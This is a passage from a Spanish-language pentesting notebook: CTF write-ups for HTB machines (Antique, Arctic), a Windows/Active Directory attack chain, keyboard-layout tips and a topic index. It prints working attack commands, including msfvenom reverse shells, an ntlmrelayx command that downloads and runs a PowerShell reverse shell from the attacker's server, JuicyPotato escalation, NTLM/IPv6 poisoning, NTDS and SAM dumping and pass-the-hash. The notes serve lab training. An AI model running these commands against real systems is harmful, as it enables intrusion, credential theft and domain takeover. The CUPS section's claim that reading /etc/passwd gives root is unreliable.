# en /tmp se crea el script exploit.c
gcc -o exploit exploit.c
./exploit
# inyecta un usuario en /etc/passwd con password "aaron"
cat /etc/passwd   # confirma la inyección; sino revisar con ls -la
```

### 6.8.4 Túnel con chisel
```bash
# clonar repo chisel y compilar:
go build -ldflags "-s -w" .
# atacante (server):
./chisel server --reverse -p 1234
# máquina remota (client):
./chisel client <ip>:1234 R:4444:localhost:4444
```
Crea un túnel entre cliente y atacante para pivotar servicios internos.

### 6.8.5 RCE vía CUPS (log injection → root)
```bash
cupsctl ErrorLog=/etc/passwd
curl -s -X GET http://<ip>:<port>/admin/log/error_log
```
Al apuntar el log de errores a `/etc/passwd` y leerlo vía el endpoint de admin, se logra
ejecución de comandos de sistema → **acceso a root**.



## 6.9 Arctic (HTB) — ColdFusion JSP RCE + JuicyPotato (SeImpersonate)

Máquina **Arctic** (HTB): RCE en **Adobe ColdFusion** vía JSP reverse shell y escalada
local con **JuicyPotato** aprovechando `SeImpersonatePrivilege`.

### 6.9.1 Recon: searchsploit + path traversal + crackstation
- Escanear puertos; buscar exploits conocidos con `searchsploit`.
- Se encuentra un **path traversal** y, en **Crackstation**, se crackean las contraseñas.

### 6.9.2 ColdFusion RCE con JSP reverse shell (msfvenom)
Se intenta explotar la plataforma **ColdFusion** de Adobe. Generar payload JSP:
```bash
msfvenom -l payloads | grep jsp
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<tu_ip> LPORT=<tu_puerto> -f jsp -o shell.jsp
```
El archivo `shell.jsp` es el web shell malicioso. Se sube a la ruta vulnerable y se invoca
para obtener la reverse shell. Del lado del atacante, en escucha:
```bash
rlwrap nc -nlvp 443
```

### 6.9.3 Enumeración de Windows y búsqueda de la flag
```bat
cd C:\
dir /r /s user.txt        # busca recursivamente archivos .txt (la flag)
whoami /priv              # muestra los privilegios del usuario actual
```
Se observa que se tiene **SeImpersonatePrivilege**.

### 6.9.4 Escalada con JuicyPotato
Se usan **JuicyPotato** y el `nc.exe` de **eternallybored** (Windows). En `C:\Windows\Temp`
se crea la carpeta de trabajo y un servidor HTTP para pasar los `.exe`:
```bat
mkdir C:\Windows\Temp\Privesc
```
```bash
# atacante:
python3 -m http.server 8000
# víctima (descarga los binarios):
certutil.exe -f -urlcache -split http://<tu_ip>:8000/<archivo.exe>
```
Ejecutar JuicyPotato (renombrado `JP.exe`) para escalar:
```bat
.\JP.exe -t * -l <port> -p C:\Windows\System32\cmd.exe -a "/c C:\Windows\Temp\Privesc\JP.exe -e cmd <tu_ip> <puerto_de_escucha>"
```
Y en el atacante:
```bash
nc -nlvp <puerto_de_escucha>
```
Esto lanza `cmd` como **administrador** (SYSTEM vía SeImpersonate).


# 7. Windows / Active Directory

Notas de pentesting de **Windows / Active Directory** (SMB, Group Policy Preferences,
RPC, Kerberos). Herramientas del ecosistema Impacket + CrackMapExec + John.

## 7.1 Enumeración SMB (escaneo de máquinas Windows)
```
crackmapexec smb <ip>
```
- Escaneo rápido de hosts Windows vía SMB (detección, usuarios, shares accesibles).

```
smbmap -H 10.10.10.100
```
- Lista los permisos de los **recursos compartidos** (shares) del host.

```
smbmap -H <ip> -r Replication/active.htb/
```
- Lista **recursivamente** el contenido de un share concreto (`-r` = recursive).

```
crackmapexec smb <ip> -u <usuario> -p <contraseña> --shares
```
- Con credenciales, lista los shares accesibles **para ese usuario** (`--shares`).

```
smbmap -H <ip> -u '<user>' -p <pass> -r Users/SVC_TGS/Desktop
```
- Recorre un path concreto dentro de un share usando credenciales (`-r` + ruta).

## 7.2 Group Policy Preferences (Group.xml → gpp-decrypt)
- Dentro de los shares (p.ej. `Replication/active.htb/`) se busca **`Group.xml`** (GPP:
  Group Policy Preferences, que guarda config de tareas/cuentas).
- Se descarga con `smbmap ... --download <ruta/Group.xml>`.
- Estos XML guardan contraseñas hasheadas en el atributo **`cpassword`**, cifrado con una
  **clave pública conocida de Microsoft** → reversible.
- `gpp-decrypt <cpassword>` — descifra y devuelve la contraseña en claro.

## 7.3 Enumeración de dominio con rpcclient
Conexión remota con credenciales:
```
rpcclient -U "SVC_TGS%<password>" <ip>
```
Dentro, comandos útiles:
- `enumdomusers` — lista los usuarios del dominio.
- `enumdomgroups` — lista los grupos del dominio.
- `querydispinfo` — info de cuentas (display).

Un solo comando (sin shell interactiva):
```
rpcclient -U "SVC_TGS%<password>" <ip> -c 'querygroupmem 0x200'
```
- `querygroupmem 0x200` — miembros de un grupo por su RID (0x200 = ejemplo).

Por RID de usuario:
```
rpcclient -U "SVC_TGS%<password>" <ip> -c 'queryuser 0x1f4'
```
- `queryuser 0x1f4` — info del usuario con RID `0x1f4` (= 500 = **Administrador**).
> Nota de voz-a-texto: se dictó `rpccclient`; el binario correcto de Impacket es `rpcclient`.

## 7.4 AS-REP roasting y enumeración de usuarios (sin contraseña)
Si solo tienes el usuario (o una lista) y no la contraseña:
```
GetNPUsers.py <ip>/ -no-pass -usersfile users.txt
```
- **AS-REP roasting:** enumera usuarios con *pre-authentication* deshabilitado y obtiene
  hashes TGT sin necesitar password.

```
kerbrute userenum --dc <ip> -d active.htb <diccionario>
```
- Fuerza bruta / enumera usuarios del dominio vía Kerberos.

**Sincronización de hora (crítica para ataques AD/Kerberos):** el ataque requiere estar
sincronizado con el DC:
```
ntpdate <ip>
```
- Ajusta tu reloj al del controlador de dominio.
- Para volver a tu hora normal tras el ataque: `date -s "<fecha y hora>"`.

## 7.5 Kerberoasting (GetUserSPNs + john)
```
GetUserSPNs.py active.htb/SVC_TGS:<pass> -request
```
- Solicita los **TGS** de las cuentas con SPN; devuelve hashes crackeables (p.ej. para el
  usuario **administrador** del dominio).
> Nota de voz-a-texto: se dictó `GetYserSPNs.py`; el binario correcto de Impacket es `GetUserSPNs.py`.

Crackear el hash con **john** + rockyou:
```
john -w:$(locate rockyou.txt) hash
```
- `rockyou.txt` = diccionario masivo de contraseñas filtradas. `$(locate rockyou.txt)`
  resuelve su ruta. El hash contiene la contraseña hasheada; john la recupera.

Verificar las credenciales obtenidas:
```
crackmapexec smb <ip> -u <usuario> -p <contraseña>
```

## 7.6 Acceso remoto / ejecución (psexec.py)
```
psexec.py <ip>/<usuario>:<pass>@<ip> cmd.exe
```
- Ejecución remota de comandos como SYSTEM/admin vía SMB (Impacket). Da una shell/cmd en
  el Windows objetivo. (Equivalente a `psexec` de Sysinternals pero desde Linux.)

---

## 7.7 Envenenamiento de tránsito (Responder + NTLM relay)

**Contexto para novatos:** en una red Windows, cuando alguien escribe mal el nombre de un
recurso de red (p.ej. `\\servidorx`), Windows intenta resolverlo primero con **LLMNR** y
**NetBIOS Name Service (NBT-NS)**, que funcionan por *broadcast* (todos en la red lo ven).
Ahí entra el ataque: nos hacemos pasar por ese recurso y capturamos la autenticación
(hash NTLMv2) del usuario, o la **reenviamos (relay)** a otra máquina.

**Responder (captura):**
```
python3 Responder.py -I eth0 -rdw
```
- `-I eth0` — interfaz de red a envenenar.
- `-r` — envenena LLMNR; `-d` — envenena NBT-NS; `-w` — sirve un proxy WPAD falso.
- Mientras corre, si una máquina pide resolver un nombre inexistente, Responder responde
  "yo soy" y captura el hash NTLMv2 (o lo relayea si corre Ntlmrelayx a la vez).

**NTLM relay (reenvío, no crackeo):**
Preparas un archivo `targets.txt` con la IP de la víctima (una por línea). Luego:
```
ntlmrelayx.py -tf targets.txt -smb2support
```
- `-tf targets.txt` — archivo de targets a los que se relega la autenticación capturada.
- `-smb2support` — soporte SMB2 (Windows moderno).
- En vez de romper el hash, Ntlmrelayx **se autentica contra la víctima usando la
  credencial del usuario envenenado**. Si el usuario es admin en el destino, puedes ejecutar
  comandos.

**Ejecutar comando / reverse shell vía relay (`-c` + nishang):**
El relay puede lanzar un comando en la máquina objetivo. Para ganar una reverse shell usamos
**nishang** (repo de scripts PowerShell ofensivos, carpeta `shells`):
1. En nishang, `Invoke-PowerShellTCP.ps1` es un reverse shell en PowerShell. Copias la línea
   que está dentro del script y creas `PS.ps1` modificando la **IP del atacante** y el
   **puerto 4646**.
2. Sirves ese script por HTTP: `python3 -m http.server 8000` (§3.1).
3. Abres el listener: `rlwrap nc -lvnp 4646` (`rlwrap` da historial/flechas en la shell).
4. Le dices al relay que fuerce a la víctima a descargar y ejecutar ese script:
   ```
   ntlmrelayx.py -tf targets.txt -smb2support -c "powershell IEX(New-Object Net.WebClient).downloadString('http://<ip>:8000/PS.ps1')"
   ```
   - `-c "..."` — comando a ejecutar en la víctima tras el relay. `IEX(...downloadString...)`
     descarga y ejecuta tu `PS.ps1` → la reverse shell llama a tu `nc` en el puerto 4646.

**Pitfalls:** el relay solo sirve si el destino **no** tiene SMB signing obligatorio y si el
usuario envenenado tiene algún privilegio allí. Si el usuario es admin en la víctima, la
shell es admin.

---

## 7.8 IPv6 poisoning con mitm6

**Por qué IPv6:** muchas redes solo configuran defensas en IPv4 y dejan IPv6 "suelto". Los
equipos Windows consultan un servidor **DHCPv6** al arrancar; si nadie responde, nosotros nos
hacemos pasar por él y les asignamos como DNS/gateway nuestra IP IPv6 → todo su tráfico
(peticiones de autenticación incluidas) pasa por nosotros.

**Envenenar el dominio por IPv6:**
```
mitm6 -d <dominio>
```
- `mitm6` spoofea DHCPv6 + anuncia una ruta IPv6 falsa; las máquinas del dominio empiezan a
  resolver por IPv6 a través del atacante ("contamina" el dominio por IPv6).

**Relay por IPv6 con Ntlmrelayx:**
```
ntlmrelayx.py -6 -wh <mi-ip> -t smb://<victima-ip> -socks -debug -smb2support
```
- `-6` — usa IPv6.
- `-wh <mi-ip>` — WPAD host (captura la auth WPAD de los clientes).
- `-t smb://<victima-ip>` — target SMB.
- `-socks` — **crea un proxy SOCKS local** tras un relay exitoso → pivoting.
- `-debug` — verbose.

---

## 7.9 SOCKS + proxychains (pivoting y dump SAM)

Tras un relay con `--socks`, Ntlmrelayx deja un SOCKS server local. Con **proxychains**
puedes enrutar cualquier herramienta por ese túnel y "moverte" dentro de la red comprometida
sin estar conectado directamente.

**Enumerar el dominio a través del túnel:**
```
proxychains cme smb <ip-dominio> -u "<usuario>" -p "<pass(lo que sea)>" -d "<dominio>"
```
- `proxychains` prefija la herramienta para que su tráfico salga por el SOCKS de ntlmrelayx.

**Dumpear el SAM (hashes locales de la máquina):**
```
proxychains cme smb <ip-dominio> -u "<usuario>" -p "<pass(lo que sea)>" -d "<dominio>" --sam 2>/dev/null
```
- `--sam` — volcado de la base SAM (cuentas y hashes locales de la máquina víctima).
- `2>/dev/null` — oculta errores/stderr para ver solo el resultado.

> Si el usuario que agarraste con el relay es **admin**, aprovéchalo: el SOCKS te da un
> túnel para correr CME/otras herramientas contra el dominio como ese usuario.

---

## 7.10 Shells remotos (psexec / wmiexec / evil-winrm)

Una vez con credenciales (o hashes), ejecutas comandos remotamente en Windows:

**psexec.py (SMB, con password):**
```
psexec.py <dominio>/<usuario>:<pass(escapando caracteres especiales)>@<ip-victima> cmd.exe
```
- Da una shell `cmd.exe` remota. Si la password tiene `@`, `:`, `%`, `/`, etc., **escápalos**
  (o usa comillas/backslashes) porque esos caracteres rompen la sintaxis `user:pass@host`.

**wmiexec.py (WMI, con hash — pass-the-hash):**
```
wmiexec.py <dominio>/<usuario>@<ip-victima> -hashes <la hash de la contraseña>
```
- Usa **WMI** en vez de SMB y autentica con la **hash NT** (sin necesitar la password en
  claro). Formato: `LM:NT` (usualmente `aad3b435b51404eeaad3b435b51404ee:<NT_HASH>`).

**evil-winrm (WinRM / PowerShell):**
```
evil-winrm -u 'SVC_SQLservice' -p <pass> -t 192.168.94.136
```
- WinRM es el "SSH de Windows" (puerto 5985/5986). Úsalo cuando detectes el puerto WinRM
  abierto (§1.1 nmap). Da una shell PowerShell estable y cómoda.

---

## 7.11 NTDS dump + pass-the-hash

**NTDS** es la base de datos de Active Directory que guarda los hashes de **todos** los
usuarios del dominio. Volcarla = comprometer todo el dominio.

**Dump NTDS vía VSS:**
```
crackmapexec smb <ip-dominio> -u "<usuario>" -p "<pass>" --ntds vss
```
- `--ntds vss` — usa Volume Shadow Copy Service para leer `ntds.dit` sin parar AD. Devuelve
  los hashes de todos los usuarios del dominio.

**Pass-the-hash (loguearte con el hash, sin crackearlo):**
```
crackmapexec smb <ip-dominio> -u "<usuario>" -H "<hash-nt>"
```
- `-H` en vez de `-p`: autenticas usando solo la hash NT (obtenida del NTDS o SAM). No
  necesitas saber la password. También sirve con `wmiexec.py -hashes ...` (§7.10).

---

# 8. Flujo típico (cadena de herramientas)

```
Recon (nmap/whatweb)
  ├─ Linux:    descubrir web (wfuzz/gobuster) → Burp/HackTricks → explotar
  │             (cmd-inj / NoSQL / PDF) → reverse shell (nc) → TTY → enum
  │             → hashcat → escalar (node → SUID bash, §2.3) → persistir
  └─ Windows/AD: crackmapexec/smbmap → GPP (gpp-decrypt)/rpcclient
                → AS-REP (GetNPUsers)/kerbrute → Kerberoasting (GetUserSPNs+john)
                → psexec.py
```

**Herramientas por fase:**
- **Recon:** `nmap` (§1.1), `whatweb` (§1.2)
- **Descubrir web:** `wfuzz` (§1.3), `gobuster` (§1.4, incl. vhost/subdominios), `searchsploit` (§1.5)
- **Interceptar/analizar:** `Burp Suite` + `FoxyProxy` (§4.2), `HackTricks` (§4.5)
- **Acceso/transferencia:** `python3 -m http.server` (§3.1), `nc` (§3.2), `tty-upgrade` (§3.3), `hashcat` (§3.4)
- **Explotación web:** `command-injection` (§4.1), `NoSQL injection` (§4.3), `inyección en PDF` (§4.4)
- **Escalada Linux:** `sudo -l` + node path traversal → SUID bash (§2.3)
- **Windows/AD:** `crackmapexec` (§7.1), `smbmap` (§7.1), `gpp-decrypt` (§7.2), `rpcclient` (§7.3), `GetNPUsers`/`kerbrute` (§7.4), `GetUserSPNs`+`john` (§7.5), `psexec.py` (§7.6)
- **Túneles:** `ssh -L` (§5.1)
- **Writeups:** §6.1–§6.9
```
# 9. Teclado — layout ES (CTF)

> Referencia general de pentest. No es específica de una máquina ("a limpiar").

## Por qué importa
En máquinas CTF / VMs el layout por defecto suele ser **us** (EE.UU.). Si tu
teclado es español y escribes contraseñas, rutas o comandos con caracteres
especiales (`|`, `@`, `#`, `~`, `\`, `ñ`, `{}[]`, `` ` ``), lo que se introduce
NO es lo que ves en pantalla -> fallos de auth, pipes rotas, regex malas.
Pon ES primero, siempre.

## Aplicar en caliente

### X11 / escritorio
```
setxkbmap es              # layout español inmediato
setxkbmap es,us           # ES + US; alterna con Alt+Shift / Win+Space
setxkbmap -print          # verifica la config activa
```

### Consola / TTY (sin X)
```
loadkeys es               # aplica en la TTY actual
```

## Persistente

### systemd (recomendado: aplica X + consola a la vez)
```
localectl set-x11-keymap es
localectl set-keymap es
localectl status          # verifica
```

### X11 manual (xorg.conf.d)
`/etc/X11/xorg.conf.d/00-keyboard.conf`:
```
Section "InputClass"
    Identifier "system-keyboard"
    MatchIsKeyboard "on"
    Option "XkbLayout" "es"
    Option "XkbModel"  "pc105"
EndSection
```

### Consola (vconsole)
`/etc/vconsole.conf`:
```
KEYMAP=es
```
Aplica con `setupcon` (o reboot).

### Debian / Ubuntu (también)
`/etc/default/keyboard`:
```
XKBMODEL="pc105"
XKBLAYOUT="es"
XKBVARIANT=""
XKBOPTIONS=""
```
Aplica: `sudo dpkg-reconfigure keyboard-configuration`

## Caracteres especiales en ES (AltGr = Right Alt)
ES usa **AltGr** para el 3er nivel. Los más usados en pentest:

- `|`  -> Shift+1
- `@`  -> Shift+2
- `#`  -> Shift+3
- `~`  -> Shift+4 (dead key: luego espacio o letra)
- `€`  -> Shift+5
- `{` `}` -> Shift+7 / Shift+8
- `[` `]` -> Shift+9 / Shift+0
- `ñ` `Ñ` -> tecla entre L y Enter
- `¿` `¡` -> AltGr+? / AltGr+!
- `\` backslash -> AltGr + tecla `<>` (sobre Left Shift); varía por variante

> ⚠️ Las posiciones exactas pueden variar según la variante de teclado.
> **Confirma en la máquina con `xev`** (X11) o `showkey` (consola) ANTES de
> fiarte para escribir una contraseña.

## Verificación rápida
```
localectl status
setxkbmap -print
cat /etc/vconsole.conf
xev                     # presiona teclas y mira el keysym resultante
showkey -a              # en consola pura
```

## Tips CTF
- Si una contraseña "correcta" no entra -> 99% layout mal. `setxkbmap es` primero.
- En shell ganada por reverse sin gráfico: `loadkeys es` + tu terminal local en ES.
- `stty raw -echo; fg` (tty-upgrade, ver tty-upgrade.md) ya deja tu terminal local
  interpretando teclas; asegúrate de que tu LOCAL también esté en ES.
- Para escribir contraseñas con símbolos raros en un one-liner, mejor
  `echo 'pass' | ...` o pegar con el portapapeles que teclearlas a ciegas.

## 10. Indice por tema

> Clasificacion por **tema / tecnica**: dado el tema que tienes enfrente, saltas a la
> seccion del manual y al writeup real donde se uso. Vista por fase: [§0](#clasificacion-por-fase);
> flujo lineal: [§8](#8-flujo-típico-cadena-de-herramientas).

### 10.1 Enumeracion de puertos
- `nmap`: escaneo basico [§1.1](#11-nmap--escaneo-de-puertos), `--script http-enum` [§6.6](#66-admirer-htb--adminer--pythonpath-hijack--suid-bash), `-sU --top-ports 100` (UDP) [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
- Puertos/servicios locales: `ss -tulnp`, `netstat -nat`, `lsof -i`, `fuser`, `/proc/<PID>/cmdline` → [§2.4](#24-enumerar-procesos-y-puertos-con-proc)
- Captura ICMP: `tcpdump -i <if> icmp -n` → [§6.7](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies)
- OS por TTL con ping → [§1.6](#16-os-fingerprinting-con-ping-ttl); detectar firewall (filtered / TTL variable) → [§1.7](#17-detectar-firewall-activo-puertos-filtered--ttl-variable)

### 10.2 Enumeracion web
- `whatweb` [§1.2](#12-whatweb--fingerprinting-web), `wfuzz` rutas [§1.3](#13-wfuzz--fuzzing-de-rutas-web) y vhost/subdominios [§6.7](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies), `gobuster` [§1.4](#14-gobuster), `searchsploit` [§1.5](#15-searchsploit--buscar-exploits)
- Interceptar/analizar: Burp Suite + FoxyProxy [§4.2](#42-burp-suite--foxyproxy), HackTricks [§4.5](#45-hacktricks-página-de-apoyo)
- Proxy de Burp en peticiones Python (`proxies=burp`) → [§6.7](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies)
- `Virtual Hosts`, `Hidden Parameters`, `API Key Leaks`, `Insecure Source Code Management` → [§11.2](#112-qué-carpeta-usar-según-la-fase)

### 10.3 SMB, FTP, SSH
- **SMB**: `crackmapexec`, `smbmap` [§7.1](#71-enumeración-smb-escaneo-de-máquinas-windows), `rpcclient` [§7.3](#73-enumeración-de-dominio-con-rpcclient), GPP/`gpp-decrypt` [§7.2](#72-group-policy-preferences-groupxml--gpp-decrypt)
- **FTP**: anonimo, flag desde archivo → [§6.5](#65-ftp-anónimo-htb--flag-desde-archivo)
- **SSH**: tuneles y reenvio de puertos `ssh -L` [§5.1](#51-túneles-y-reenvío-de-puertos-con-ssh); credenciales sacadas de `env` en el contenedor → [§6.7](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies)
- Cadena SMB/AD completa → [§7](#7-windows--active-directory)

### 10.4 Escalada de privilegios en Linux
- Enumeracion basica [§2.1](#21-enumeración-básica-de-linux); `sudo -l` → [§6.6](#66-admirer-htb--adminer--pythonpath-hijack--suid-bash)
- sudo + node + path traversal → SUID bash [§2.3](#23-escalada-sudo-node)
- SUID bash via `os.system('chmod u+s /bin/bash')` → [§6.3](#63-xss--osystem-rce--suid-bash), [§6.6](#66-admirer-htb--adminer--pythonpath-hijack--suid-bash)
- PYTHONPATH hijack (sudo ejecuta script Python) → [§6.6](#66-admirer-htb--adminer--pythonpath-hijack--suid-bash)
- DirtyPipe CVE-2022-0847, compilado con `gcc` en /tmp → [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
- Montar sda2 / Docker → root → [§6.1](#61-escalada-a-root-vía-docker-y-montar-sda2)
- `uname -a` → version del kernel → buscar CVE/exploit → [§6.7](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies), [§11.2](#112-qué-carpeta-usar-según-la-fase)

### 10.5 Explotacion de vulnerabilidades
- Inyeccion de comandos [§4.1](#41-inyección-de-comandos-command-injection), NoSQL (login Node.js) [§4.3](#43-nosql-injection-login-nodejs), inyeccion en PDF [§4.4](#44-inyección-en-pdf), XSS → `os.system` RCE [§6.3](#63-xss--osystem-rce--suid-bash)
- Adminer + `LOAD DATA LOCAL INFILE` [§6.6](#66-admirer-htb--adminer--pythonpath-hijack--suid-bash); dashboard RCE [§6.4](#64-sea-htb--dashboard-root-rce)
- ColdFusion (Adobe) RCE via JSP con `msfvenom` [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate); path traversal [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate); CUPS log injection [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
- Reverse shells: `bash -i >& /dev/tcp/...` [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups), listener `nc`/`rlwrap nc` [§3.2](#32-listener-con-netcat--reverse-shell) y [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate), upgrade a TTY [§3.3](#33-tratamiento-de-consola-upgrade-a-tty), `telnet exec` [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
- Buscar exploits: `searchsploit` [§1.5](#15-searchsploit--buscar-exploits), CVE Exploits / nuclei / Metasploit [§11.2](#112-qué-carpeta-usar-según-la-fase)
- Cracking de hashes: `hashcat` [§3.4](#34-hashcat--crackeo-de-hashes), Crackstation [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)

### 10.6 Movimiento lateral y tuneles
- `chisel` (server/client, `R:4444:localhost:4444`) → [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
- `ssh -L` [§5.1](#51-túneles-y-reenvío-de-puertos-con-ssh); SOCKS + `proxychains` [§7.9](#79-socks--proxychains-pivotingsam)
- `psexec.py` [§7.6](#76-acceso-remoto--ejecución-psexecpy), `wmiexec`/`evil-winrm` [§7.10](#710-shells-remotos-psexecwmiexcevil-winrm), pass-the-hash [§7.11](#711-ntds-dump--pass-the-hash)
- Responder + NTLM relay [§7.7](#77-envenenamiento-de-tránsito-responder--ntlm-relay); IPv6 poisoning con mitm6 [§7.8](#78-ipv6-poisoning-mitm6)
- Transferencia de archivos: `python3 -m http.server` [§3.1](#31-servidor-http-con-python) y [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate), `certutil` [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate), `wget` [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)

### 10.7 Windows y Active Directory
- `whoami /priv`, `cd C:\`, `dir /r /s user.txt` → [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)
- SeImpersonatePrivilege + JuicyPotato (`JP.exe`), `nc.exe` eternallybored → [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)
- GPP [§7.2](#72-group-policy-preferences-groupxml--gpp-decrypt), AS-REP roasting [§7.4](#74-as-rep-roasting-y-enumeración-de-usuarios-sin-contraseña), Kerberoasting [§7.5](#75-kerberoasting-getuserspns--john), NTDS dump [§7.11](#711-ntds-dump--pass-the-hash)
- Cadena completa → [§7](#7-windows--active-directory); repo hermano InternalAllTheThings → [§11](#11-recursos-y-cheatsheets-externos)

### 10.8 Contenedores y Docker
- Deteccion: `hostname`, `ip a`, `env` (credenciales), codename/hits → [§6.7](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies)
- Escalar montando sda2 → root → [§6.1](#61-escalada-a-root-vía-docker-y-montar-sda2)
- Caveat PID namespace en `/proc` → [§2.4](#24-enumerar-procesos-y-puertos-con-proc)

### 10.9 Otros servicios y payloads
- SNMP: `snmpwalk -c public -v2c`, `snmp-mibs-downloader`, hex con `xxd -ps -r` → [§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)
- `msfvenom` payload JSP `java/jsp_shell_reverse_tcp` → [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate)
- `python3 -m http.server` como callback → [§6.6](#66-admirer-htb--adminer--pythonpath-hijack--suid-bash)
- Catalogo de payloads por vulnerabilidad → [§11](#11-recursos-y-cheatsheets-externos)
- Writeups completos por maquina → [§6](#6-writeups-máquinas-resueltas)

## 11. Recursos y cheatsheets externos

> Referencias de consulta: solo equipos/redes propias o laboratorios autorizados.
> Complementan los índices [§0](#clasificacion-por-fase) (por fase) y
> [§10](#10-indice-por-tema) (por tema).

### 11.1 PayloadsAllTheThings (swisskyrepo)
- **Repo**: https://github.com/swisskyrepo/PayloadsAllTheThings
- **Versión web**: https://swisskyrepo.github.io/PayloadsAllTheThings/
- **Qué es**: lista de payloads y bypasses para **Web Application Security**, organizada
  por vulnerabilidad (una carpeta por tema). Cada carpeta trae `README.md` (descripción +
  cómo explotarla + varios payloads), `Intruder/` (listas para Burp Intruder), `Images/` y
  `Files/`. Plantilla para capítulos nuevos: `_template_vuln`.
- **Repos hermanos** de la familia *AllTheThings*: **InternalAllTheThings** (Active
  Directory e Internal Pentest Cheatsheets) y **HardwareAllTheThings** (hardware/IoT).

### 11.2 Qué carpeta usar según la fase

**Reconocimiento** ([§0](#clasificacion-por-fase), [§1](#1-reconocimiento))
- `Methodology and Resources`, `Virtual Hosts` (→ fuzzing vhost con wfuzz,
  [§6.7](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies)), `Hidden Parameters`,
  `API Key Leaks`, `Insecure Source Code Management`, `Insecure Management Interface`,
  `Insecure Direct Object References`, `Insecure Randomness`, `DNS Rebinding`.

**Explotación** ([§4](#4-explotación-web))
- `Command Injection` → inyección de comandos ([§4.1](#41-inyección-de-comandos-command-injection))
  y reverse shells ([§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups))
- `NoSQL Injection` → login Node.js ([§4.3](#43-nosql-injection-login-nodejs))
- `XSS Injection` → XSS → `os.system` RCE ([§6.3](#63-xss--osystem-rce--suid-bash))
- `Directory Traversal`, `File Inclusion`, `Client Side Path Traversal` → path traversal
  ([§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate))
- `Upload Insecure Files` → subida del `shell.jsp` en ColdFusion ([§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate))
- Otros: `SQL Injection`, `Server Side Template Injection`, `Server Side Request Forgery`,
  `XXE Injection`, `XSLT Injection`, `XPATH Injection`, `LDAP Injection`, `GraphQL Injection`,
  `Insecure Deserialization`, `JSON Web Token`, `OAuth Misconfiguration`, `SAML Injection`,
  `Request Smuggling`, `CRLF Injection`, `Prototype Pollution`, `CSV Injection`, `Zip Slip`,
  `Web Cache Deception`, `Race Condition`, `Business Logic Errors`, `CORS Misconfiguration`.

**Escalamiento / CVE** ([§0](#clasificacion-por-fase))
- `CVE Exploits`: resumen de los CVEs grandes de los últimos 15 años + herramientas
  (Trickest CVE repo, Nuclei templates, Metasploit Framework, cvedetails.com). Cubre
  EternalBlue (CVE-2017-0144), Apache Struts 2 (CVE-2017-5638), Drupalgeddon 2
  (CVE-2018-7600), BlueKeep (CVE-2019-0708), Citrix ADC (CVE-2019-19781), Heartbleed
  (CVE-2014-0160), Shellshock (CVE-2014-6271) y React2Shell (CVE-2025-55182, CVSS 10.0).
- Patrón que ya usamos: `uname -a` → identificar versión/kernel → buscar CVE y exploit
  ([§6.7](#67-analytics-ewpt--docker-fingerprinting--fuzzing--proxies)) → p. ej. DirtyPipe
  CVE-2022-0847 ([§6.8](#68-antique-htb--snmp--telnet--dirtypipe--chisel--cups)).
  Metasploit / `msfvenom` aparece en [§6.9](#69-arctic-htb--coldfusion-jsp-rce--juicypotato-seimpersonate).

**Windows / Active Directory** ([§7](#7-windows--active-directory))
- El repo hermano **InternalAllTheThings** es el equivalente para pentest interno / AD
  (GPP → [§7.2](#72-group-policy-preferences-groupxml--gpp-decrypt), Kerberoasting →
  [§7.5](#75-kerberoasting-getuserspns--john), pivoting, etc.).
- De PayloadsAllTheThings aplican también `Java RMI` e `Insecure Deserialization`.

### 11.3 Cómo usarlo en una máquina
1. Identifica la fase y la tecnología ([§0](#clasificacion-por-fase),
   [§8](#8-flujo-típico-cadena-de-herramientas)).
2. Busca la carpeta del repo por nombre de vulnerabilidad o servicio.
3. En su `README.md` están descripción y payloads; `Intruder/` trae las wordlists para
   Burp ([§4.2](#42-burp-suite--foxyproxy)).
4. Contrasta con el writeup propio (§6.x) donde ya se usó esa técnica en una máquina real:
   el repo da el catálogo de payloads, tus apuntes dan el contexto de cuándo funcionó.

